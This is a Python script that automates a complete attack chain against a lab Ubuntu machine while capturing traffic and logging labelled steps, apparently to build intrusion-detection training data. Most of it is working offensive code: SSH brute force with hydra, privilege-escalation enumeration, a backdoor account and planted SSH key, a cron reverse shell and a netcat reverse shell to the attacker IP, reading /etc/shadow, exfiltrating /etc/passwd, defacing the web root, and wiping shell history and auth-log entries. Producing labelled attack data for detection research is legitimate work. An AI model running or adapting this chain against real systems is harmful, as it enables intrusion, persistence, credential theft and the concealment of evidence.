#!/usr/bin/env python3
"""
Attack Script: Ubuntu1 Target
Executes the planned attack chain against Ubuntu1, logs Ground Truth,
and manages network capture automatically.
"""

import subprocess
import paramiko
import csv
import os
import time
import signal
from datetime import datetime

TARGET_IP = "192.168.153.137"
TARGET_USER = "john"
TARGET_PASS = "1"
ATTACKER_IP = "192.168.153.129"
INTERFACE = "eth0"

KALI_PUBLIC_KEY = (
    "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQDHULnUtt+i1dtwbWh0FYDvfZqd9zGy/t0vZRQRFXIqRCLQV20xHMuLYhr9NhYOJONxbi2IIUqKqqDTAOKmBmWDc5JJWuxffMc5X/LSLX/Aby79xsdPhNrPCEOOenyW86yDmr2jvmulgCWcgNt4qNHdPh6NXCg1xgZHR/ExU4e/WGDI8GXgBA1+ri87faqtnPLVb90V1IGnvBzfi5og97tWshvLrM82LmouDTvx/Zgxh0SBdlMcoXJtT784MzweWAbdHA+jsv3/F1j6soivCH9zcTbsqqDpg21eEhN1ATND4pbg00DWK8In5iGToc9BG1ZLxXQ8UWIEppitMJAdv3uadmtXd0vk+XPIssNEE8qRkmWdQkE/G0MLpAOWcYnPHLsdDYU4eQfNym08kt5qaW1Y+K1/UvxhazL9WMp9kpyjVDITwKfP9qt4bvcYjsUOoNtjrVt/C89cbKScoToTIvz9W85OHdpElEmB0qDnFTJBYuO+HTd9CzyPTEv0eHlmLeKmTi9+mzZ4hzJw8oxk/nUjapQkir2vbsQugYqtI96UBgTAz1wRCO01HP8XetHoTnN7peivZfdPv0cBWUEpcsQRGqYjvZUVeXBj344ViXoTyEBkg2w7nuE9zaCs3M6cD2GZxxdd1R/gB6rgqJSCwK5K1YmHdKUloDYjnGSUGOTBHw== kali@kali"
)

OUTPUT_DIR = "ubuntu1_attack_results"
GROUND_TRUTH_FILE = os.path.join(OUTPUT_DIR, "ground_truth_log.csv")
PCAP_FILE = os.path.join(OUTPUT_DIR, f"ubuntu1_attack_{datetime.now().strftime('%Y%m%d_%H%M%S')}.pcap")


# ============================================================
# Ground Truth Logger
# ============================================================
def init_ground_truth():
    os.makedirs(OUTPUT_DIR, exist_ok=True)
    with open(GROUND_TRUTH_FILE, "w", newline="") as f:
        writer = csv.writer(f)
        writer.writerow(["Attack_Number", "Start_Time", "End_Time", "Activity", "Type", "Command", "Result"])


def log_ground_truth(attack_num, start_time, end_time, activity, atype, command, result):
    with open(GROUND_TRUTH_FILE, "a", newline="") as f:
        writer = csv.writer(f)
        writer.writerow([attack_num, start_time, end_time, activity, atype, command, result])


# ============================================================
# Network Capture Control
# ============================================================
def start_capture():
    process = subprocess.Popen(
        ["tcpdump", "-i", INTERFACE, "-w", PCAP_FILE, "-U"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    time.sleep(1)
    print(f"[+] Capture started. PID: {process.pid}, File: {PCAP_FILE}")
    return process


def stop_capture(process):
    process.send_signal(signal.SIGTERM)
    process.wait()
    print(f"[+] Capture stopped. Saved to: {PCAP_FILE}")


# ============================================================
# Local command execution (on Kali, e.g. nmap, hydra, gobuster)
# ============================================================
def run_local(command_list, timeout=120):
    try:
        result = subprocess.run(command_list, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                                 text=True, timeout=timeout)
        return result.stdout + result.stderr
    except subprocess.TimeoutExpired:
        return "ERROR: command timed out"
    except Exception as e:
        return f"ERROR: {str(e)}"


# ============================================================
# Remote command execution on the target via SSH (paramiko)
# ============================================================
def run_remote(command, use_sudo=False, username=TARGET_USER, password=TARGET_PASS):
    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(TARGET_IP, username=username, password=password, timeout=10)

        if use_sudo:
            command = f"echo '{password}' | sudo -S {command}"

        stdin, stdout, stderr = client.exec_command(command)
        out = stdout.read().decode(errors="ignore")
        err = stderr.read().decode(errors="ignore")
        client.close()
        return out + err
    except Exception as e:
        return f"ERROR: {str(e)}"


# ============================================================
# Helper: run one attack step with automatic timing + logging
# ============================================================
def execute_step(attack_num, activity, atype, command_desc, func, *args):
    print(f"\n{'='*60}")
    print(f"[Attack #{attack_num}] {activity}")
    print(f"{'='*60}")
    start_time = datetime.now().isoformat()
    result = func(*args)
    end_time = datetime.now().isoformat()
    print(result[:500] if isinstance(result, str) else result)
    log_ground_truth(attack_num, start_time, end_time, activity, atype, command_desc, "Executed - see output log")
    return result


# ============================================================
# Helper: manual/interactive step — waits for the user
# ============================================================
def manual_step(attack_num, activity, atype, instructions):
    print(f"\n{'='*60}")
    print(f"[Attack #{attack_num}] {activity}  (MANUAL STEP)")
    print(f"{'='*60}")
    print(instructions)
    start_time = datetime.now().isoformat()
    input("\n>>> Perform the action manually now, then press ENTER here to continue... ")
    end_time = datetime.now().isoformat()
    log_ground_truth(attack_num, start_time, end_time, activity, atype, instructions, "Manual step performed")


# ============================================================
# MAIN ATTACK SEQUENCE
# ============================================================
def main():
    print("=" * 60)
    print("   UBUNTU1 ATTACK CHAIN")
    print("=" * 60)

    init_ground_truth()
    capture_proc = start_capture()

    try:
        # --- Reconnaissance ---
        execute_step(1, "Port & Service Scan", "Suspicious",
                     "nmap -sV -p- 192.168.153.137",
                     run_local, ["nmap", "-sV", "-p-", TARGET_IP])

        execute_step(2, "Web Directory Enumeration", "Suspicious",
                     "gobuster dir -u http://192.168.153.137 -w common.txt",
                     run_local, ["gobuster", "dir", "-u", f"http://{TARGET_IP}",
                                  "-w", "/usr/share/wordlists/dirb/common.txt", "-q"])

        # --- Initial Access ---
        execute_step(3, "SSH Brute Force", "Suspicious",
                     "hydra -l john -P custom_wordlist.txt ssh://192.168.153.137",
                     run_local, ["hydra", "-l", TARGET_USER, "-P", "custom_wordlist.txt",
                                  f"ssh://{TARGET_IP}"])

        execute_step(4, "Successful SSH Login (verification)", "Suspicious",
                     "ssh john@192.168.153.137 'whoami'",
                     run_remote, "whoami; id")

        # --- Privilege Escalation enumeration ---
        execute_step(5, "Sudo Misconfiguration Enumeration", "Suspicious",
                     "sudo -l",
                     run_remote, "sudo -l", True)

        execute_step(6, "SUID Binary Enumeration", "Suspicious",
                     "find / -perm -u=s -type f",
                     run_remote, "find / -perm -u=s -type f 2>/dev/null")

        # --- Additional PrivEsc reconnaissance (filtering out noisy Snap paths) ---
        execute_step("6b", "SUID Binaries (excluding Snap sandboxed paths)", "Suspicious",
                     "find / -perm -u=s -type f | grep -v snap",
                     run_remote, "find / -perm -u=s -type f 2>/dev/null | grep -v snap")

        execute_step("6c", "Writable System Files Enumeration", "Suspicious",
                     "find / -writable -type f | grep -v /proc|/snap",
                     run_remote, "find / -writable -type f 2>/dev/null | grep -v '/proc\\|/snap' | head -50")

        execute_step("6d", "Linux Capabilities Enumeration", "Suspicious",
                     "getcap -r /",
                     run_remote, "getcap -r / 2>/dev/null")

        manual_step(7, "Sudo/SUID/Capability PrivEsc Attempt (GTFOBins)", "Suspicious",
                    "Review the output of steps 6, 6b, 6c, and 6d above. SSH in manually and attempt "
                    "privilege escalation using any exploitable SUID binary, writable file, or capability "
                    "found (cross-reference with GTFOBins: https://gtfobins.github.io/).\n"
                    f"  ssh {TARGET_USER}@{TARGET_IP}")

        execute_step(8, "Writable /etc/passwd Check", "Suspicious",
                     "ls -la /etc/passwd",
                     run_remote, "ls -la /etc/passwd")

        execute_step(9, "Cron Jobs Writable Check", "Suspicious",
                     "find /etc/cron* -writable",
                     run_remote, "find /etc/cron* -writable 2>/dev/null")

        manual_step(10, "LinPEAS Enumeration", "Suspicious",
                    f"On Kali, serve linpeas.sh via a simple HTTP server, then on the target run:\n"
                    f"  wget http://{ATTACKER_IP}:8000/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh")

        # --- Persistence ---
        execute_step(11, "Backdoor User Creation", "Suspicious",
                     "sudo useradd -m backdoor_user",
                     run_remote, "useradd -m -s /bin/bash backdoor_user", True)

        execute_step(12, "SSH authorized_keys Backdoor", "Suspicious",
                     "echo <kali_pubkey> >> ~/.ssh/authorized_keys",
                     run_remote, f"mkdir -p ~/.ssh && echo '{KALI_PUBLIC_KEY}' >> ~/.ssh/authorized_keys "
                                  f"&& chmod 600 ~/.ssh/authorized_keys")

        execute_step(13, "Cron Reverse Shell Persistence", "Suspicious",
                     "crontab entry for reverse shell",
                     run_remote, f"(crontab -l 2>/dev/null; echo '* * * * * /bin/bash -c "
                                  f"\"bash -i >& /dev/tcp/{ATTACKER_IP}/4445 0>&1\"') | crontab -")

        # --- Impact & Exfiltration ---
        manual_step(14, "Netcat Reverse Shell", "Suspicious",
                    f"On Kali: nc -lvnp 4446\n"
                    f"On target (via SSH session): bash -i >& /dev/tcp/{ATTACKER_IP}/4446 0>&1")

        execute_step(15, "Sensitive File Access", "Suspicious",
                     "cat /etc/shadow",
                     run_remote, "cat /etc/shadow", True)

        execute_step(16, "Web Defacement", "Suspicious",
                     "modify index.html",
                     run_remote, "echo '<h1>Hacked</h1>' > /var/www/html/index.html", True)

        manual_step(17, "Data Exfiltration via SCP", "Suspicious",
                    f"On Kali:\n  scp {TARGET_USER}@{TARGET_IP}:/etc/passwd ./exfiltrated_passwd")

        manual_step(18, "Data Exfiltration via Netcat (HTTP-style transfer)", "Suspicious",
                    f"On Kali: nc -lvnp 9000 > exfiltrated_via_transfer.txt\n"
                    f"On target (via SSH session): cat /etc/passwd | nc {ATTACKER_IP} 9000")

        # --- Anti-Forensics ---
        execute_step(19, "Bash History Clearing", "Suspicious",
                     "history -c; rm ~/.bash_history",
                     run_remote, "history -c && rm -f ~/.bash_history")

        execute_step(20, "Auth Log Tampering", "Suspicious",
                     "sed -i delete backdoor_user lines from auth.log",
                     run_remote, "sed -i '/backdoor_user/d' /var/log/auth.log", True)

    finally:
        stop_capture(capture_proc)
        print(f"\n[+] Ground Truth log saved to: {GROUND_TRUTH_FILE}")
        print(f"[+] Capture saved to: {PCAP_FILE}")
        print("=" * 60)
        print("   UBUNTU1 ATTACK CHAIN COMPLETE")
        print("=" * 60)


if __name__ == "__main__":
    main()
